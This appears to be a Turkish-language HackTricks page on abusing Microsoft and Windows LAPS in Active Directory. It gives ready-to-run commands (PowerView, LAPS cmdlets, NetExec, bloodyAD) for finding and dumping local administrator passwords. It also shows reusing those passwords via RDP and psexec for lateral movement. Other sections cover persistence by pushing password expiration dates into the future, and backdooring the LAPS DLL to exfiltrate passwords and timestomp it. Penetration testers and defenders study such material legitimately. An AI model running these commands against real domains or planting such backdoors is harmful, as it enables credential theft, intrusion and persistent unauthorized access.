# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

Bir değerlendirme sırasında şu anda karşılaşabileceğiniz **2 LAPS çeşidi** vardır:

- **Eski Microsoft LAPS**: yerel yönetici parolasını **`ms-Mcs-AdmPwd`** özniteliğinde, sona erme zamanını ise **`ms-Mcs-AdmPwdExpirationTime`** özniteliğinde saklar.
- **Windows LAPS** (Nisan 2023 güncellemelerinden bu yana Windows'a yerleşik): eski modu taklit edebilir; ancak yerel modda **`msLAPS-*`** özniteliklerini kullanır, **parola şifrelemeyi**, **parola geçmişini** ve etki alanı denetleyicileri için **DSRM parolası yedeklemesini** destekler.

LAPS, etki alanına katılmış bilgisayarlardaki **yerel yönetici parolalarını** yönetmek ve bu parolaları **benzersiz, rastgele oluşturulmuş ve sık sık değiştirilen** hale getirmek için tasarlanmıştır. Bu öznitelikleri okuyabiliyorsanız genellikle etkilenen ana makinede **yerel yönetici olarak yetki yükseltebilirsiniz** . Birçok ortamda önemli olan yalnızca parolanın kendisini okumak değil, parola özniteliklerine erişim yetkisinin **kime devredildiğini** de bulmaktır.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>Eski Microsoft LAPS öznitelikleri

Etki alanındaki bilgisayar nesnelerinde, eski Microsoft LAPS'ın uygulanmasıyla iki öznitelik eklenir:<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**: **düz metin yönetici parolası**
- **`ms-Mcs-AdmPwdExpirationTime`**: **parolanın sona erme zamanı**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Windows LAPS öznitelikleri

Yerel Windows LAPS, bilgisayar nesnelerine çeşitli yeni öznitelikler ekler:<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**: şifreleme etkin değilse JSON olarak saklanan açık metin parola verisi
- **`msLAPS-PasswordExpirationTime`**: planlanmış sona erme zamanı
- **`msLAPS-EncryptedPassword`**: şifrelenmiş geçerli parola
- **`msLAPS-EncryptedPasswordHistory`**: şifrelenmiş parola geçmişi
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**: etki alanı denetleyicileri için şifrelenmiş DSRM parola verileri
- **`msLAPS-CurrentPasswordVersion`**: GUID tabanlı sürüm takibi; daha yeni geri alma algılama mantığı tarafından kullanılır (Windows Server 2025 orman şeması)

**`msLAPS-Password`** okunabiliyorsa değer; hesap adını, güncelleme zamanını ve açık metin parolayı içeren bir JSON nesnesidir. Örneğin:<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>Etkin olup olmadığını kontrol et

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>LAPS Parola Erişimi

`\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol` konumundan **ham LAPS ilkesini indirebilir** ve ardından **`Parse-PolFile`** [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser) paketindeki komutla bu dosyayı insanlar tarafından okunabilir biçime dönüştürebilirsiniz.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>Eski Microsoft LAPS PowerShell cmdlet’leri

Eski LAPS modülü yüklüyse aşağıdaki cmdlet’ler genellikle kullanılabilir:

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>Windows LAPS PowerShell cmdlet’leri

Yerel Windows LAPS, yeni bir PowerShell modülü ve yeni cmdlet’lerle birlikte gelir:

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

Burada birkaç operasyonel ayrıntı önemlidir:<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** , **eski LAPS**, **şifrelenmemiş Windows LAPS** ve **şifrelenmiş Windows LAPS** verilerini otomatik olarak işler.
- Parola şifreliyse ve **okuyabiliyor** ancak **şifresini çözemiyorsanız** , cmdlet şifresi çözülmüş parolayı döndüremese bile **`Source`**, **`DecryptionStatus`** gibi meta verileri döndürür; **`AuthorizedDecryptor`** da bunlara dahildir.
- **Şifrelenmiş Windows LAPS** sisteminde **okuma izni** ile **şifre çözme izni** **farklı denetimlerdir**. OU / nesne okuma erişimine sahip olmak, **`msLAPS-EncryptedPassword`** değerinin şifresini çözebileceğiniz anlamına gelmez.
- **Parola geçmişi** yalnızca **Windows LAPS şifrelemesi** etkin olduğunda kullanılabilir.
- Etki alanı denetleyicilerinde döndürülen kaynak **`EncryptedDSRMPassword`** olabilir.

Bu, bir değerlendirme sırasında kullanışlıdır; çünkü **`AuthorizedDecryptor`** alanı **veri bloğunun hangi kullanıcı veya grup için şifrelendiğini** göstererek başarısız bir parola okuma girişimini çoğu zaman yeni bir ayrıcalık yükseltme hedefine dönüştürür.

### PowerView / LDAP

**PowerView** , **parolayı kimin okuyabildiğini ve nasıl okuyacağını** belirlemek için de kullanılabilir:

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

**`msLAPS-Password`** okunabiliyorsa döndürülen JSON'u ayrıştırın ve parola için **`p`** , yönetilen yerel yönetici hesabının adı için **`n`** değerini alın.

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

Bu **`n`** alanı yeni dağıtımlarda önemlidir; çünkü **Windows LAPS otomatik hesap yönetimi** , yerleşik **`Administrator`** hesabı yerine bir **özel hesabı** hedefleyebilir; daha yeni **Windows 11 24H2 / Windows Server 2025** sistemleri bu hesap adını **rastgeleleştirebilir** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / uzak araçlar

Modern araçlar hem eski Microsoft LAPS'ı hem de Windows LAPS'ı destekler.

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- Güncel **NetExec** sürümleri **`ms-Mcs-AdmPwd`**, **`msLAPS-Password`** ve **`msLAPS-EncryptedPassword`** özniteliklerini destekler.
- **`pyLAPS`** , Linux üzerinden **eski Microsoft LAPS** için hâlâ kullanışlıdır; ancak yalnızca **`ms-Mcs-AdmPwd`** özniteliğini hedefler.
- **`LAPS4LINUX`**, **`dpapi-ng`** tabanlı araçlar ve güncel **NetExec** iş akışları gibi daha yeni çok platformlu araçlar, Windows dışı ana bilgisayarlardan **yerel Windows LAPS** işlemlerini de gerçekleştirebilir.
- Ortamda **şifrelenmiş Windows LAPS** kullanılıyorsa, basit bir LDAP okuması yeterli değildir; ayrıca **yetkili bir şifre çözücü** (veya etki alanının çevrimdışı DPAPI-NG kök anahtarı malzemesi gibi eşdeğer şifre çözme malzemesi) olmanız gerekir.<sup>[[5]](#references)</sup>
- **Windows 11 24H2 / Windows Server 2025** üzerinde, yönetilen yerel yöneticinin her zaman **`Administrator`** olduğunu varsaymayın. Otomatik hesap yönetimi özel bir hesap oluşturabilir ve isteğe bağlı olarak adını rastgele belirleyebilir; bu nedenle **`--laps`** seçeneğini geniş ölçekte kullanmadan önce, hesap adını **`n`** / **`Account`** üzerinden bulun.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>Dizin eşitleme kötüye kullanımı

Her bilgisayar nesnesine doğrudan okuma erişiminiz yerine etki alanı düzeyinde **dizin eşitleme** haklarınız varsa, LAPS yine de ilginizi çekebilir.

**`DS-Replication-Get-Changes`** ile **`DS-Replication-Get-Changes-In-Filtered-Set`** veya **`DS-Replication-Get-Changes-All`** birleşimi, eski **`ms-Mcs-AdmPwd`** gibi **gizli / RODC tarafından filtrelenen** öznitelikleri eşitlemek için kullanılabilir. BloodHound bunu **`SyncLAPSPassword`** olarak modeller. Çoğaltma hakları hakkında bilgi için [DCSync](dcsync.md) sayfasına bakın.

## LAPSToolkit

[LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit), çeşitli işlevlerle LAPS numaralandırmasını kolaylaştırır.<sup>[[6]](#references)</sup>\
İşlevlerden biri, **LAPS'ın etkin olduğu tüm bilgisayarlar için** **`ExtendedRights`** ayrıştırmasıdır. Bu, özellikle **LAPS parolalarını okumak için yetki devredilmiş** **grupları** gösterir; bunlar genellikle korumalı gruplardaki kullanıcılardır.\
Bir etki alanına **bilgisayar katmış** olan **hesap** , söz konusu ana bilgisayar üzerinde `All Extended Rights` alır ve bu hak, **hesaba** **parolaları okuma** olanağı verir. Numaralandırma, bir ana bilgisayardaki LAPS parolasını okuyabilen bir kullanıcı hesabını ortaya çıkarabilir. Bu, LAPS parolalarını okuyabilen **belirli AD kullanıcılarını hedeflememize** yardımcı olabilir.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>NetExec / CrackMapExec ile LAPS Parolalarını Dökme

Etkileşimli bir PowerShell oturumunuz yoksa, bu ayrıcalığı LDAP üzerinden uzaktan kötüye kullanabilirsiniz:

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

Bu işlem, kullanıcının okuyabildiği tüm LAPS sırlarını döker ve farklı bir yerel yönetici parolasıyla ağ içinde yatay hareket etmenizi sağlar.

## <span class="translation-source-anchor" id="using-laps-password"></span>LAPS Parolasını Kullanma

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>LAPS ile Kalıcılık

### <span class="translation-source-anchor" id="expiration-date"></span>Son Kullanma Tarihi

Yönetici olduktan sonra, **son kullanma tarihini gelecekte bir tarihe ayarlayarak** parolaları **elde etmek** ve bir makinenin **parolasını** **güncellemesini** **engellemek** mümkündür.

Eski Microsoft LAPS:

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

Yerel Windows LAPS bunun yerine **`msLAPS-PasswordExpirationTime`** kullanır:

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> Bir **yönetici** **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`** kullanırsa parola yine döndürülür, veya **Parolanın süresinin ilke gereğinin ötesine geçmesine izin verme** etkinse.

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>Yeni Windows LAPS sürümlerinde anlık görüntü geri yüklemesiyle ilgili uyarı

Eski anlık görüntü / imaj geri yükleme yöntemleri, yeni **Windows LAPS** dağıtımlarına karşı **daha az güvenilirdir** . **Windows 11 24H2 / Windows Server 2025** üzerinde, orman şeması **`msLAPS-CurrentPasswordVersion`** (**Windows Server 2025 orman şeması**) içeriyorsa, istemci, yerel olarak önbelleğe alınmış GUID'yi AD'de depolanan değerle karşılaştırır ve geri yükleme **tutarsız bir durum** oluşturduğunda parolayı **hemen döndürür** .

Uygulamada bu, anlık görüntü tabanlı kalıcılığın veya önceden bilinen eski bir yerel yönetici parolasını yeniden kullanma girişimlerinin, bir sonraki olağan süre sonuna kadar ayakta kalmak yerine hızla geçersiz kılınabileceği anlamına gelir.<sup>[[2]](#references)</sup>

Bu koruma yalnızca **AD destekli Windows LAPS** için geçerlidir ve geri yüklenen makinenin **AD'de yeniden kimlik doğrulaması yapabilmesine** bağlıdır. Makine artık AD ile iletişim kuramıyorsa, **parola geçmişi** veya **AD yedeklerine erişim** yine de işe yarayabilir.

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>Otomatik hesap yönetimine müdahale uyarısı

**Otomatik hesap yönetimi** etkinleştirildiğinde, yönetilen yerel yönetici hesabının yaşam döngüsünü Windows LAPS yönetir. Bu hesabı beklenmedik biçimde yeniden adlandırma, yeniden yapılandırma veya başka şekilde kurcalama girişimleri **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`** hatasıyla reddedilebilir, bu nedenle yönetilen LAPS hesabını gizlice değiştirmeye dayanan kalıcılık yöntemleri, yeni uç noktalarda daha az güvenilirdir.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>AD yedeklerinden geçmiş parolaları kurtarma

**Windows LAPS şifrelemesi + parola geçmişi** etkinleştirildiğinde, bağlanan AD yedekleri ek bir gizli bilgi kaynağı olabilir. Bağlanmış bir AD anlık görüntüsüne erişebiliyor ve **kurtarma modunu** kullanabiliyorsanız, canlı bir DC ile iletişim kurmadan önceki kayıtlı parolaları sorgulayabilirsiniz.<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

Bu durum en çok **AD yedeklerinin çalınması**, **çevrimdışı adli incelemenin kötüye kullanılması** veya **felaket kurtarma ortamlarına erişim** sırasında önem taşır.

### <span class="translation-source-anchor" id="backdoor"></span>Arka kapı

Eski Microsoft LAPS'in özgün kaynak kodu [burada](https://github.com/GreyCorbel/admpwd) bulunabilir; bu nedenle kodun içine (örneğin `Get-AdmPwdPassword` yöntemi içinde, `Main/AdmPwd.PS/Main.cs` dosyasında) yeni parolaları bir şekilde **dışarı sızdıran veya bir yerde saklayan** bir arka kapı yerleştirmek mümkündür.

Ardından yeni `AdmPwd.PS.dll` dosyasını derleyip makineye `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll` konumuna yükleyin (ve değiştirilme zamanını değiştirin).

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft LAPS'e Giriş – Yerel Yönetici Parolası Çözümü](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Windows Server Active Directory için Windows LAPS şeması ve izin uzantıları](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Windows LAPS ve Windows Server Active Directory'yi kullanmaya başlama](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Windows LAPS hesap yönetimi modları](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [LAPS 2.0'un İç İşleyişi - XPN Infosec Blog](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit - leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
